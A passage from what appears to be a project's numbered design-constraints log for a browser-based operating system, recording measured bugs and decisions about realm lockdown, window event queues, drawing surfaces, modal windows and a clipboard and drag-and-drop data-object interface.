    | `…; child-src 'none'` | the same — Firefox treats them alike here |
    | `default-src 'none'; script-src 'self' blob:; connect-src 'none'` | starts, runs its graph |
    | no policy | starts |

    **The failure is silent by nature**, which is most of why it survived a green suite and an
    adversarial review: a worker that will not start fires an error event with an EMPTY message, no
    filename and line 0, so the kernel's `worker.onerror` could only report
    `process 1 runtime: error`. The operator reported that string; nothing in the suite could have.
    **Removed, and nothing is lost:** `src/libos/lockdown.mjs` deletes `Worker`, `SharedWorker` AND
    `URL.createObjectURL`, so a process cannot construct a worker at all. With the directive gone,
    the `nestedWorker` row reads `reached` under every policy delivery and
    `refused  TypeError: URL.createObjectURL is not a function` under the strip.
    **With it out, M6 passes end to end in Firefox** — every binding refused, the kernel's bytes
    intact, the bypass program faulted, `/proc` reading `state: zombie, exitkind: 1, exitvalue: 6`,
    verdict ok in 530 ms.
207. **Constraint 175 was right and the price is now measured.** "The suite drives one engine" was
    recorded as a gap after M4a's `setPointerCapture`; M6 is the second time an engine split landed
    in shipped code, and this one disabled the whole system rather than one window's drag. Both
    were found by a human opening the page, not by 394 green expectations. What made the second one
    cheap to find was a switch that already existed: `serve.py --no-csp` is M6's own negative
    control, and one run with it told the difference between "the policy" and "something else in
    the realm" in under a minute.
    **Firefox is reachable for a bench without a CDP driver**: `firefox --headless --screenshot`
    renders the page, and a page that prints its own log as text is readable from a PNG. Holding
    the load event open with a slow subresource is what makes the capture land after the page has
    finished. That is how 206's table was taken.

## M6 from a prompt, which is where two more things surfaced

208. **The exec loader refuses a half-computed specifier.** `bench/m6-realm/program.mjs` would not
    run from the shell at all — the shell answered `ENOEXEC` — because `linkProgram` extracts EVERY
    string literal following `import(` and compares it to the allowlist, so
    `import("da" + "ta:…")` is seen as the specifier `"da"` and the whole file is refused
    (constraint 139's deliberate breadth, working). The program now assembles the URL away from the
    call site. **The loader is therefore a third layer the page's own spawn does not have** — the
    page keeps its URL-based loader (D18), so a program that loads from the page may still be
    refused from the filesystem.
209. **M6 is observable from the shell, and that is the fastest way to see it.**
    `/bench/m6-realm/program.mjs p_show` prints, from inside a process the SHELL spawned, every
    binding it cannot reach and the one channel it can:

        navigator.storage    refused  TypeError: Cannot read properties of undefined …
        fetch                refused  ReferenceError: fetch is not defined
        indexedDB            refused  ReferenceError: indexedDB is not defined
        URL.createObjectURL  refused  TypeError: URL.createObjectURL is not a function
        import(data:)        refused  TypeError: Failed to fetch dynamically imported module …
        eval                 refused  EvalError: … violates the following Content Security Policy
        syscalls             REACHED  stat(/) answered mode 755 — the channel is the way out
        nothing reached. The realm is stripped and the policy is in force.

    `p_fault` does the same from the other side: the process dies of SIGABRT and the page logs
    `FAULT pid 4: TypeError: … (reading 'getDirectory')` with a stack through
    `src/libos/process.mjs`. A program a SHELL started is in the same stripped realm as one the
    page started. Two conventions had to meet: a shell passes POSIX argv where argv[0] is the
    program NAME, while every bench orchestrator uses argv[0] as a mode. The program detects the
    shape instead of taking a flag.


## M7 — a window is a file description

210. **The "(Starting…)" caption is unreachable and is deleted.** With `win_create` the window is
    made BY the process that will read it and the fd exists from the window's first instant, so
    there is no window waiting for a first opener (constraint 181). `openedEver`, `starting()` and
    the third caption are gone, and `Win.setHealth` takes one argument.
211. **`/dev/console` is gone, and so is the character-device mechanism under it.** It was the one
    row `CHARDEVS` ever had — a name whose `open` produced a kernel object rather than bytes, and
    the one thing on a read-only generated filesystem that could be opened for writing. With the
    row removed the mechanism had no caller, so `SynthFS.chardevAt`, the `chardev` field on a
    generated node, the `chardev` branch in `open(2)` and the kernel's `openChardev` are deleted
    with it. **ENXIO is no longer reachable from `open`.** `docs/DECISIONS.md` D25 recorded the
    expiry when the special case was created; this is it.
212. **A program fetch that fails at the transport must be retried, and it was not — the kernel
    panicked.** `programText` bounded the fetch at 5 s and retried ONCE (constraint 155), but the
    retry covered only `AbortController` firing. `fetch` reports every network-level failure as
    `TypeError: Failed to fetch` with no status, and that was rethrown: it escaped `programText`
    through `programImage` and `spawnBatch` to `self.onmessage`, which has no `try`/`catch`, so
    the kernel reported `panic` and the page reported `timed out waiting for spawned`.
    **Measured: three failures in six runs of `scripts/check.py --only m7 --prove-failure`, and
    none in eight after the fix.** `www/m7.html` is where it surfaced because it boots five
    kernels and takes ~75 ranged GETs plus four program fetches through one local server in 17 s.
    The fix splits by CAUSE: an abort is the deadline, a `TypeError` is the transport and is
    retried, and an HTTP status — which `response.ok` raises as a plain `Error` — is never retried.
    **It is a check now, both ways.** `bench/kernel-churn/probe.py --drop` closes the first program
    fetch before a single byte and serves the real program on the retry: every kernel must still
    boot and spawn, AND at least one must report a non-zero `transport` retry. With the four lines
    removed, 1 of 4 kernels stalls at `spawned`. The claim this corrects was written in that probe:
    its note said a dropped connection "would reject the fetch and `spawn` would already answer
    -ENOEXEC without any deadline". The spawn did not answer -ENOEXEC; it took the kernel down.
    **And the retry alone was not enough.** A run then lost BOTH attempts in the same instant:
    - **The listen backlog was five**, `socketserver`'s default. One page boots six kernels, a
      `/usr` mount is fifteen ranged GETs, and Chrome opens up to six connections per origin at
      once — so a SYN arriving while five are queued is REFUSED, which `fetch` reports as
      `TypeError: Failed to fetch`. `serve.Server` sets it to 128, and `scripts/check.py` and
      `bench/kernel-churn/probe.py` build their servers from that class.
    - **The retry had no backoff.** 60 ms now — long enough for a listen queue to drain, short
      enough that a spawn still answers well inside the 5 s deadline.
217. **A destroyed window keeps its queue, and the first version did not — which made `WEV_CLOSE`
    unreachable.** `destroy()` cleared the event ring and then queued its own `WEV_DESTROYED`
    notice. The page's X button posts `win-in [WEV_CLOSE]` and then `win-gone` as two messages, and
    the kernel serves them in order — so the close record was queued and wiped two messages later.
    A relay parked in `poll` rather than in `read` never saw it, `src/bin/term.mjs`'s arm for it
    was dead code, and the keystrokes typed just before the window closed went with it. **Found by
    an independent critic; nothing in `www/m7.html` or `scripts/check.py` would have caught it**,
    which is why M7 has a sixth proof that clicks the real close box. The queue is kept, the notice
    is appended, and room for it is made by dropping the OLDEST — the one place constraint 213's
    rule is inverted, because the record naming the window that went is the one a reader cannot do
    without.
218. **A worker that never starts gets one retry from the page, counted and reported.** A Worker
    that will not start fires an error with an empty message (constraint 207). `www/m7.html` boots
    six kernels in seventeen seconds and it cost about one run in seven: `kernel worker:
    undefined`, a BROKEN check and nothing to fix. The page retries ONCE with a fresh worker,
    increments `globalThis.M7.bootRetries` and says which attempt failed and why; five consecutive
    `--prove-failure` runs are clean. It covers ONLY a worker that never reached `up`.
213. **A window's event queue is bounded per fd, the newest is dropped, and the count is
    published.** `WIN_EVENT_CAP` = 256 records = 4 KiB, the same order as the pty's input queue.
    Charged against the fd rather than the process, so a window nobody is reading does not starve
    the same process's pipe. **The NEWEST is dropped and not the oldest**: the oldest event is the
    one whose age the not-responding detector is measuring, so dropping it would hide the wedge the
    detector exists to report. `dropped` is in `/proc/<pid>/win/<winid>` whether or not it is zero.
214. **A proof's exit condition must not be satisfiable by the system's own setup, and M7's first
    one was.** `bench/m7-win/poller.mjs` ran until every fd in its poll set had woken it once — and
    the page reports each frame's geometry the instant it builds it, so both windows had a
    `WEV_RESIZE` queued before anything was typed and all three fds were ready on the FIRST poll.
    Measured: `wokeBy {0:1, 3:1}` with `keysSeen {}`, the program exiting before a key was pressed.
    It now runs until each window has delivered a KEY and the pipe has delivered bytes or end of
    input. Two more of the same class, both found by `bench/m7-win/controls.py`: an overflow clause
    whose fixture pushed 256 identical events, so "the oldest came out" held under a mutation that
    dropped the oldest; and a cascade clause that compared the posted id list against the ids the
    same call returned, which is constraint 120's `None == None` in a new place.
215. **The first window landed on fd 0**, because `spawn` leaves fd 0 free and nothing held it —
    constraint 94's defect through a different call. Measured: `fds: [0, 3]` for a process whose
    first window was its stdin. `bench/m7-win/poller.mjs` opens `/dev/zero` first. **And the pipe
    in the same poll set was `undefined`**, because `pipe2` answers `{rfd, wfd}` and the program
    read `{read, write}`: `poll` reported POLLNVAL for fd `undefined`, which is READY, so the
    pipe's clause passed on an fd that did not exist.
216. **A window is destroyed when the last description on it closes, and `win_destroy` on a parent
    takes its children with it across processes.** Two halves of one rule: a window with no fd is a
    frame with nothing behind it (constraint 179), and a dialog outliving the window it belongs to
    is what M9 exists to prevent. The authority is narrow — a child accepts it by naming a parent,
    and it travels one way only. The destroyed window queues ONE last `WEV_DESTROYED` record before
    refusing further reads, so the process that lost a window to another process's call learns why
    rather than reading a bare errno; `bench/m7-win/controls.py --only notice-too-late` puts that
    ordering back the wrong way round and six checks move.

## M8's prerequisite experiment, measured before anything was built

219. **A transferred `OffscreenCanvas` cannot reach a parked process, and `CLAUDE.md` said the
    surface would be one.** `PLAN.md` §5 and `CLAUDE.md` both carried it as settled and nobody had
    measured whether the transfer can arrive. `bench/m8-surface/probe.py` measures it against a
    worker shaped like a process: one SAB, one port, and the same `Atomics.wait` park every
    blocking syscall uses.

    **Chrome 157, a 640×400 canvas posted while the worker was parked:**

    | the worker had the canvas | |
    | --- | --- |
    | after 400 ms of synchronous work | **no** |
    | after 600 ms parked in `Atomics.wait` | **no** — the one that decides it |
    | after awaiting one macrotask | **yes**, 594 ms after it was posted |
    | and drawing on it then | `rgba(74,155,216,255)` — it works once it is there |
    | the page's own copy afterwards | detached: "OffscreenCanvas object is detached" |

    So a transfer is undeliverable **to a process that is doing anything**: `postMessage` needs an
    event-loop turn and a process turns its loop only where a program `await`s, which no
    synchronous program does and which the syscall stub cannot do. Three further consequences: a
    transfer is one-way and one-shot, so there is no front/back pair and no cheap flip; the kernel
    could not revoke a surface it had given away, which constraint 49's admission controller and
    constraint 17's cap both need; and a canvas living in a process is a releasable resource in a
    process, which constraint 15 forbids.
    **M8 therefore builds a kernel-owned surface driven through the syscall channel**, and
    `docs/DECISIONS.md` D31 carries the choice with what it rejected. The `win_*` calls are still
    right, but not for the reason the old sentence gave: a window needs identity, an owner and an
    fd, and none of that is a transfer.

## M8 — the window surface

220. **The surface budget is a ceiling, it answers ENOMEM, and it is given back.** 64 M device px
    across every window of every process, just above the 58–63 M wall gap-04 measured, and 16 M for
    any one surface — a maximized window at dpr 2 is 3.69 M (constraint 49), so one surface may be
    four of those and a typo is refused.
    **The errno carries the difference between "ask for less" and "give up".** A surface past the
    per-surface cap is **EINVAL**. The budget itself is **ENOMEM and never EAGAIN**, because a
    caller told to try again would try for ever. `bench/m8-surface/controls.py --only
    budget-as-einval` substitutes EINVAL, which collapses "the system is full" into "your argument
    was wrong".
    **Revocation is the other half, and it is the half a transferred handle could not have had.**
    Destroying a window releases its area before the window goes; a resize charges the DIFFERENCE
    and not the sum, or fifty resizes of one window exhaust a budget a program never exceeded.
    Measured in a browser: 18 window-sized surfaces granted, the 19th ENOMEM, and the same size
    granted again after the windows were destroyed.
221. **One content mode per window, and `write(2)` on a surfaced window is EINVAL.** The page has
    replaced the terminal widget with a canvas, so cells have nowhere to go. They are REFUSED
    rather than accepted and dropped. A draw on the same window still succeeds, which is what makes
    the refusal about the MODE rather than about a window that stopped answering.
222. **A display list is one syscall per batch, and its record is fixed width.** 32 bytes — a u16
    op, a u16 flags, six i32 arguments and a reserved word — so a batch that could split an op in
    half cannot make the kernel's count and the page's replay disagree about where the next op
    starts. `DL_MAX_OPS` is DERIVED from `MAX_INLINE` (2,043 ops), never written as a number, and
    the libos splits a longer list rather than refusing it.
    **The arguments are signed and the colour slot is not.** A rectangle may legitimately start off
    the left edge of a surface, so a clamp at zero would move a shape rather than clip it; and
    `0xRRGGBBAA` with the alpha set is NEGATIVE as an i32. Both are asserted in `src/abi.mjs`'s
    `selfTest`. **The reserved word is the growth mechanism**: a seventh argument can be added
    without changing the record size, and a record size that changes is a batch the two sides count
    differently.
223. **A pointer event is a window event, in surface pixels, and a buttonless move replaces a tail
    buttonless move.** The surface is scaled to its client area by CSS, so the page converts a
    browser event into the process's own coordinates — a process knows only its own surface.
    **This constraint said "and a hover is not sent" until M19, and its argument was a prediction
    that measured true.** It read: "**A move is sent only while a button is down**: a hover would be
    one event per `pointermove` against a 256-record queue (constraint 213), so a second of hovering
    would overflow a queue the process is being asked to drain." The overflow it predicted is real;
    what was wrong was the remedy.
    **The overflow is the append's, not the hover's.** Measured by `bench/m19-hover/probe.py` over
    500 driven buttonless `mouseMoved` dispatches into one `files` window, Chrome 158 headless /
    macOS 26.7.2 / Apple M2 Pro, each world served from its own patched copy of the tree:

    | world, into a program that is NOT draining | `queued` | `coalesced` | `dropped` | ring at the end |
    | --- | --- | --- | --- | --- |
    | appended, one record per move | +501 | +0 | **+247** | 256 of 256 |
    | tail-replaced | +2 | **+499** | +0 | 4 of 256 |

    49% of the stream lost with the ring at its cap, against nothing lost and four records held. One
    of the two `queued` in the replaced world is a `WEV_FOCUS`, the first synthetic or driven mouse
    event into a Chrome page, and must be subtracted by anyone asserting these numbers; Firefox
    queues none. Confirmed in Firefox 156 with REAL trusted input over `scripts/bidi.py`
    (`bench/m19-hover/firefox-hover.py`): `dropped +246`, `coalesced +499` — the same counts at
    **2.7× the stream rate** (6,695 ms against 17,929 ms), so the figure is a COUNT and not a rate.
    **A draining program loses nothing either way and coalesces nothing**: `dropped +0`,
    `coalesced +0`, 501 records handed straight to a parked reader in both worlds. Which is why **a
    clause asserting the coalescing MUST use a held fixture** (`files --no-drain`).
    **Replacement, not summing, and not a separate event kind.** A stale hover position has no
    history worth keeping, unlike M17's wheel notches, so `Window.pushPointer`
    (`src/kernel/wins.mjs`) overwrites the tail record in place. A merge returns WITHOUT calling
    `push`: `queued` counts records that entered the ring and `coalesced` the offers that did not,
    `unreadSince` does not restart, and no `pollWake` is needed because a ring already holding a
    record was already readable. `/proc/<pid>/win/<winid>` prints the absolute
    `queued:`/`coalesced:`/`dropped:` a check asserts.
    **`coalesced` is shared by three mechanisms** — M16's client-box replacements, M17's wheel sums
    and M19's hovers — so a check that asserts a rise in it MUST settle the geometry first and
    assert the geometry count unchanged across the stream, or it is reading a resize as a hover.
224. **Two things the first M8 runs corrected, both of which looked like failures and were not.**

    - **One colour, two renderings.** The pattern proof compared `cssColor(op.a4)` — alpha 0–1 —
      against a pixel read out of that canvas with `getImageData`, which reports alpha as a 0–255
      byte. `rgba(74,155,216,1)` against `rgba(74,155,216,255)`: four clauses red over four pixels
      that were exactly right. `src/abi.mjs` now renders both from one unpacking.
    - **A frame report for a window that is gone is a RACE, not an error.** A process can create
      and destroy a window while both messages are still in the page's queue. The kernel posted an
      `error` for it, and a program that created and destroyed eighteen windows turned a green
      check red with four of them. Counted as `lateGeoms` and published in `win-state`, because a
      page reporting geometry for windows that never existed WOULD be a defect.

225. **Four things an independent critic found in M8, and the first one accepted a lie.**

    - **`win_draw` was the only handler that did not bound its byte length by `MAX_INLINE`.** It
      checked that the length matched the declared op count and nothing else — and `subarray`
      CLAMPS rather than throwing, so a caller declaring 3,000 ops with a matching length had the
      kernel charge 2,043.875 ops, the page replay 2,043 ops of whatever the region last held, and
      the call return **0**. Constraint 9's rule, missed in one place. `bench/m8-surface/greedy.mjs`
      asserts four refusals and one acceptance THROUGH `env.syscall`, because the libos would never
      send a lying count.
    - **The page's replay truncated a torn batch**, which made `decodeDrawOps`'s own refusal
      unreachable from the only caller that matters — while the docstring three lines above
      promised the opposite. It passes the whole length now and lets it throw.
    - **A pointer coordinate is signed and the event record is not.** `a` and `b` are u32 because
      a key event's inline bytes and a resize's cell counts are unsigned; a capture keeps
      delivering moves after the pointer leaves the surface, so a negative x is the normal case and
      read back as 4,294,967,289. `pointerAt` in `src/abi.mjs` is the one place that is undone.
    - **A surfaced window stopped emitting focus events, and its keys stopped being counted.** The
      focus and blur listeners belonged to the TEXT widget the surface replaces; and the trusted /
      synthetic key accounting lives in that widget, so a surfaced window could have satisfied a
      "real keystroke" clause with a key the page dispatched to itself. Both are wired in
      `#wirePointer` now, and the widget's counts are retired into the host's at the mode switch.

    Four more were smaller: the record size written as a literal twice (which admitted a fractional
    op count), the content-mode refusal counted as a dead frame's, a probe clause that asserted
    "something negative" where it named an errno, and a mutation whose name did not match its
    substitution.

## M9 — owner, modality, close-request

226. **The kernel owns the stack, because modality has to be enforced and not drawn.** A page that
    owned the z-order could be asked to put a window above the modal that blocks it, and would —
    it has no way to know better. So `win_raise` (53) is a syscall, the kernel computes the blocker
    by walking the owner chain, and `win-stack` carries the WHOLE order to the page rather than a
    "raise this one" instruction. SerenityOS's server owns the same list and computes the same
    thing in `Window::blocking_modal_window` (`docs/research/08-hobbyist-os-survey.md`).
    **Input suppression is the other half, and without it "modal" means only "stays on top".** A
    key or a pointer event to a blocked window is refused and counted; a resize, a focus change, a
    close request and a destroy notice are NOT, because a window that missed those would be wrong
    about the world once the modal went away. The count is in `/proc/<pid>/win/<winid>` as
    `suppressed`, because a program whose keys silently stopped arriving has no other way to tell
    that from a keyboard that stopped working.
227. **An owned window is two axes, and M9's own plan had one.** `modal ∈ {none, window, app,
    system}` describes the SCOPE and SerenityOS's enforced `WindowMode` describes the BEHAVIOUR. A
    tooltip and a save dialog are the proof: both are "owned by that window" and nothing else about
    them is the same.

    | | |
    | --- | --- |
    | scope | `WMODAL_WINDOW` its owner and the owner's ancestors · `WMODAL_APP` every window of the OWNER's process · `WMODAL_SYSTEM` everything outside the modal's own subtree |
    | mode | `WMODE_MODELESS` ordinary · `WMODE_PASSIVE` and `WMODE_RENDER_ABOVE` ride up with the owner and block nothing · `WMODE_BLOCKING` rides up AND refuses the raise |

    **App scope asks the owner's pid, not the dialog's**, which is the point of a broker: a
    picker's dialog runs in the picker and is owned by the requesting app's window.
    `bench/m9-modal/controls.py --only app-scope-is-own-pid` is that clause's control. A window
    with no owner may not be window- or app-modal — both scopes walk a chain that is not there —
    and `win_set` answers EINVAL rather than storing a modality no rule covers.
    **The rule is one sentence and it was written backwards for an hour.** A blocking window blocks
    nobody in ITS OWN subtree, and beyond that its scope says who. The first version excluded the
    RAISING window's subtree instead, which broke the headline case: a save dialog IS its editor's
    child, so the editor was excluded from being blocked by its own dialog. **The stack order
    looked right the whole time**, because a dialog rides up with its owner either way; what gave
    it away was typing into the blocked window. `--only backwards-subtree` moves 17 checks.
228. **A close is a request, and the page no longer acts on it.** The X posts `WEV_CLOSE` and
    NOTHING else: the frame stands until the window's own process calls `win_destroy`. That is
    constraint 44's second half, and SerenityOS does the same (`window_close_request`).
    **A process that ignores it is not a trap, and that needed nothing new.** The close event sits
    uncollected, so M7's not-responding detector starts its clock: the caption greys at 1,000 ms
    and End Process appears at 5,000. The hatch kills the PROCESS rather than removing the frame,
    because removing the frame would leave a process running with a window it still thinks it has.
    **M7's own close proof changed with this.** It asserted that a `WEV_DESTROYED` record arrives
    as well as the close, which was right when the PAGE destroyed the window. A program that
    destroys its own window is not told and does not need to be, so the clause now asserts that the
    PROGRAM is what acts — by the ids `win_destroy` returns.

## M9's critic — nine findings, nine fixes

An independent critic read M9 with none of this author's context. Every finding was verified
against the code before it was acted on, and every one became a check.

229. **`appOf` read the owner chain from the wrong end, so an APP-modal dialog froze a process it
    had no relationship with.** `ancestors()` is NEAREST-FIRST, so the owner is `[0]` and the root
    is the last element; `appOf` took the last. At depth 1 those are the same number, and every
    fixture owned at depth 1. With `pane` (pid 10) owning `doc` (pid 20) owning an APP-modal `ask`
    (pid 30): the dialog blocked pid 10 — which owns neither window — and left `doc`, the window it
    is modal OVER, typable and raisable above it. `bench/m9-modal/probe.mjs` carries the
    three-process chain now.
230. **A new window went on the kernel's stack and the page was never told, so it painted behind a
    window that had been clicked.** `create` pushed the id and posted only `win-create`. The
    kernel's order was RIGHT, which is the hard version of this bug: `src/wm/winhost.mjs` assigns a
    `z-index` only when it RENDERS an order, so a window that had been raised carried one and a
    window created afterwards carried none — and `z-index: auto` loses to any number. Reproduced by
    hand on `www/m7.html?live=1`. `win-create` is posted first and the order second, because the
    page resolves an order into frames it must already know about.
231. **`blockingFor` ran the whole table walk per pointer sample.** `feed` asks it on every key and
    pointer event, and a drag streams moves while the button is down — so a `paint` stroke on a
    desktop with no modal anywhere ran `live()`, and `subtree()` with its quadratic membership
    test, per motion sample. Constraint 18 requires O(interested); with nothing blocking the
    interested set is empty. `anyBlocking()` is a `for` over `byId` with an early return.
    **And it must not be a cache.** The first version was an epoch counter bumped by `create`,
    `destroyTree` and `setModal`; it answered stale for every caller that writes `mode` directly,
    which the host probe does — twelve assertions about suppression went green against a kernel
    suppressing nothing. A derived value is recomputed from its source.
232. **A passive window raised directly took the global stack.** `src/abi.mjs` defines PASSIVE as
    "raised WITH its owner and never above a sibling", and only the RIDER half was implemented. A
    click lands on a tooltip's frame like any other and the page posts `win-raise` for it, so a
    status bubble ended up above its owner's siblings and above other processes' windows. A raise
    of a passive window is redirected to the nearest ancestor that is not passive.
233. **Suppression covered the client area and not the frame, so a blocked window could still be
    dragged around under its own modal.** A drag and an arrow-key move are handled page-side from
    end to end (`src/wm/window.mjs`) and never reach `feed`, and the `pointerup` posted a geometry
    the kernel accepted. That is the gesture a user tries first. The kernel computes the blocked set
    and sends it WITH the order; `#startDrag` and `#barKey` both refuse. The proof drives a REAL
    mouse drag and real arrow keys and asserts the same keys DO move a window that nothing blocks —
    without that half it would pass against a key route that never worked.
234. **The ownerless-modal guard tested `scope === 1 || scope === 2`**, which is the enum's ORDER
    copied into a second file. `selfTest` asserts only that the scope set is dense from 0, so
    reordering it would leave that line guarding the wrong two scopes: an ownerless window would
    become APP-modal and a legitimate SYSTEM-modal would be refused EINVAL. The guard moved into
    `WinMgr.setModal`, the file that names the scopes.
235. **One counter carried two races.** A geometry report for a destroyed window and a CLICK for a
    destroyed window are both races the page cannot avoid, and both incremented `lateGeoms` — which
    is published as the number that tells a benign race from a page reporting geometry for windows
    that never existed. `lateRaises` is its own field.
236. **System scope needs no privilege, and the documented escape did not exist for it.** Any
    program in `/usr/bin` can take `WMODAL_SYSTEM` + `WMODE_BLOCKING` and freeze every other
    window. Constraint 228 promised End Process at 5,000 ms, and that is driven by UNCOLLECTED
    events: a process that keeps reading its own queue never goes stale, and the windows it froze
    get nothing queued either. No button appeared anywhere and the only way out was closing the tab.
    **The gate is not the fix, because there is nothing to gate on**: no capability system exists.
    So the GUARANTEE is the escape — End Process is offered on a system-modal blocker's own frame
    for as long as it holds that scope, whatever its health. `winopen -S` takes the scope.
    **And the hatch is declared not to depend on enforcement.** `--negative no-modal` breaks the
    blocking path and the button must still appear: it is keyed to the scope the program ASKED for.
237. **An empty `moves` tuple scored as a pass.** `bench/m9-modal/controls.py` compared declared
    against moved by set difference, so a mutation declaring nothing had no missing and no extra
    and printed `ok` — which is how `app-scope-is-own-pid` broke the APP-scope rule, moved zero
    checks, and was reported as verified for as long as it existed. A control must move a NAMED
    subset. The harness refuses the empty set.

## Two bugs a reader found by USING the desktop

Neither was caught by 494 passing expectations: every check reaches the filesystem and the terminal
through the page's supervisor path, and a person reaches them by typing.
`bench/shell-reports/repro.py` types.

238. **A mountpoint must be a real directory on the volume beneath it, and it was not.** The mount
    table resolves by longest component prefix (`src/fs/mounts.mjs`), so `/usr` worked without
    existing anywhere. Two things asked the volume underneath, and both are what a person types
    first:

    | | |
    | --- | --- |
    | `ls /` | the root volume has no entry for `/usr`, `/proc`, `/dev`, `/tmp` or `/bench`, so the listing is EMPTY. Everything is there and nothing is visible |
    | `cd /usr/..` | normalizes to `/`, which is the root mount — and `resolveMount` hands the root volume the path WITH the `..` intact, deliberately, because it is the only filesystem that resolves `..` against a real parent and follows symlinks first. So the volume resolves `/usr/..` and answers ENOENT on `/usr` |

    **One fix for both symptoms**: the kernel creates each mountpoint as a directory (mode 0o555)
    before mounting over it. Done at boot and not in a fresh volume's image, because a volume
    seeded before this change exists and constraint 28 forbids reseeding it.
    A read-only volume cannot be given one, so the mount still happens and the gap is reported in
    `win-state`'s `mountpoints`. `scripts/check.py --negative no-mountpoints` is the world the
    reader met: m5 goes red on exactly one expectation and the other 38 HOLD, because nothing about
    executing a program depends on its mountpoint being visible from the directory above it.
239. **`term`'s ceiling bounds idle time, not the session.** A second terminal opened by typing
    `term &` died after 30 seconds. Every page spawns its own terminal with `--ceiling 3600000`, so
    the only caller left on the 30-second default was a HUMAN. The reason a deadline exists
    survives: a stopped relay raises no error, since a parked `poll` and a thinking shell are both
    legitimate, so the relay carries its own deadline and reports with its counters attached. The
    default is 30 minutes of silence.
    **And the clock starts after setup, not at entry.** Measured against the program's start, a
    `--ceiling 4000` terminal exited before its own window appeared: opening a pty and spawning
    `sh` takes longer than that and produces no wake while it happens.
    **Both edges are checked**: busy past the deadline must live (34 s of typing against it), and
    idle past it must exit (16 s of silence against an explicit 8 s). Without the second, "it
    survives being used" also describes a deadline that was deleted. `term &` is in the hint
    block of every live page now.

## M10 — the typed data object: clipboard and drag-and-drop

240. **A clipboard call with no format tag is an ABI defect, and `clipboard_read` /
    `clipboard_write` are deleted.** `docs/designs/REVIEW-FINDINGS.md` §2 is the finding:
    `clipboard_write(bytes)` "leaves a receiver structurally unable to distinguish a pasted PNG
    from pasted UTF-8". Five `dataobj_*` calls replace the two — `create`, `set`, `get`, `offer`,
    `open` — and the clipboard and a drag are the same object published to two destinations, which
    is why `offer` and `open` are two calls and not four.
    **The offer is a bitmask and the format table is closed**, a deliberate departure from the
    review's "registerable format table": a drop target has to decide whether it can accept a
    payload DURING the gesture, before any bytes exist, so the offer travels as one word in a
    register and in an event record's `c` field. Four formats: `DOBJ_TEXT`, `DOBJ_PATHS` (Windows'
    CF_HDROP — absolute paths, NUL-separated), `DOBJ_PNG` (opaque) and `DOBJ_BITMAP`
    (`[u32 w][u32 h]` then RGBA8). `src/abi.mjs` is the one place the packing lives.
241. **The payload is kernel-owned, and a data object is a file description.** Both gestures need
    the payload to outlive the process that made it: a clipboard whose bytes lived in the copying
    process is empty the moment that process exits, and a drag must survive its source entering
    DYING mid-drag. So the object is refcounted kernel-side and a process holds an FD — which means
    `close(2)`, `dup(2)`, spawn inheritance and reap teardown already release it and a process
    still holds only integers (constraint 15). The references are the fds, plus the clipboard slot,
    plus a live drag session, plus any uncollected drop. `www/m10.html` KILLS the copier with End
    Process and pastes afterwards; `bench/m10-data/probe.mjs` destroys the source's window mid-drag
    and the drop still lands. **`read(2)` and `write(2)` on one are -EINVAL**: the bytes are reached
    by `dataobj_get(fd, format)` and the kind refuses rather than choosing a format for the caller.
242. **Publishing seals.** From the moment an object reaches the clipboard or a drag session,
    `dataobj_set` answers **-EPERM**: two processes reading one object must not be shown different
    bytes. -EPERM and not a silent no-op, because a program that believed its write landed would
    publish one thing and mean another.
243. **There is no `DRAG_OVER`, and the reason is arithmetic.** A drag IS a pointer with a button
    down, so an event per motion sample arrives at full rate — and `WIN_EVENT_CAP` is 256 records,
    about a second of moves (constraint 223). `push` drops the NEWEST event, so **the record
    discarded would be the DROP itself**. Enter, leave and drop are EDGES: at most three per target
    per gesture.
    **And the four drag records are the kernel's to produce.** `WinMgr.feed` is the page's route
    into a window's event queue and it REFUSES them, counted. The page reports where the pointer is
    (`drag-at`, `drag-drop`); which window is the target, whether it may be one, and what the
    payload is belong to `src/kernel/dataobj.mjs` — the division M9 made for the stack. Without the
    refusal a page could post a `WEV_DROP` naming an offer no object carries.
244. **A drag needs a button the kernel saw go down, and it is bounded by idle time.** There is one
    pointer, so there is one drag session, and a second is **-EBUSY**: a program that could begin
    one unprompted would hold it until a pointerup that is never coming. So
    `dataobj_offer(DOBJ_WHERE_DRAG)` asks the kernel's OWN record of the pointer — `WinMgr.pointer`,
    written BELOW the modal suppression so a press a modal refused is not a gesture a program may
    build on — and answers **-EPERM** when no button is down in that window.
    **And a suppressed pointer event clears the gate.** Found by reading the code rather than by a
    failing check, and it is a fail-open hole in a fail-closed rule: press in window A, move over a
    window a modal BLOCKS, release there — the release is suppressed too, so the kernel would still
    believe a button was held in A. A suppressed pointer event means the kernel no longer knows
    where the pointer is, so it records exactly that. `bench/m10-data/probe.mjs` asserts both edges.
    **The bound is on idle time and not on the gesture**, which is constraint 239's correction made
    before the same mistake happened twice: every motion sample re-arms `DRAG_IDLE_MS`.
    `bench/m10-data/controls.py --only session-age-bound` is the mutation that bounds the age.
245. **A drop is not retained if its event did not queue.** A target whose queue is full drops its
    newest event — the drop — so the payload would be held for a collection that can never happen,
    charged against the budget until that window died, and the source would be told an effect took
    place: a MOVE source would then delete the original. The honest answer is the one a source can
    act on: nothing was dropped, effect 0, counted as `dropsLost`. **And a drop is one-shot**: the
    pending reference is handed to the opener, and an uncollected one is released with its window.
246. **The payload is accounted, and the two ceilings are two errnos.** `DOBJ_MAX_BYTES` is one
    object's own ceiling and answers **-EFBIG**; `DOBJ_BUDGET_BYTES` is every live object's together
    and answers **-ENOMEM** — M8's budget argument applied to the other kernel-owned allocation
    (constraint 220), ENOMEM rather than EAGAIN because a ceiling is not a transient. One errno for
    both is the defect M3's `truncate` shipped when it answered ENOENT where it owed EROFS.
    `DOBJ_CAP` bounds live objects per process.
247. **A format that was never offered is -ENOTSUP; an unknown format is -EINVAL; and one that is
    offered and not yet written is -ENOENT.** Three refusals and three errnos, because they are
    three facts: the first will never be readable, the second is not a format at all, and the third
    may become readable. An image view that asked for a bitmap and was handed a path list is
    `PLAN.md` §5's own control, "the image paste must fail cleanly, not silently paste a path".
    **And a program writes what the kernel granted, not what it asked for.** `dataobj_create`
    returns the offer it settled on and it may be narrower. The first version of
    `--negative text-only` broke everything because two programs treated a refused format as fatal:
    the clipboard was empty, the gesture never ran, and 21 of 25 clauses went red. It must also
    never SUBSTITUTE: writing the path as TEXT because TEXT is what was granted is the failure
    being prevented.
248. **A drop's position is in the window's own unit: surface pixels for a surfaced window, CELLS
    for a text one.** Those are the two units this ABI already has — `WEV_POINTER` is surface pixels
    and `WEV_RESIZE` is cells. One renderer in `src/wm/winhost.mjs`, beside the hit test that
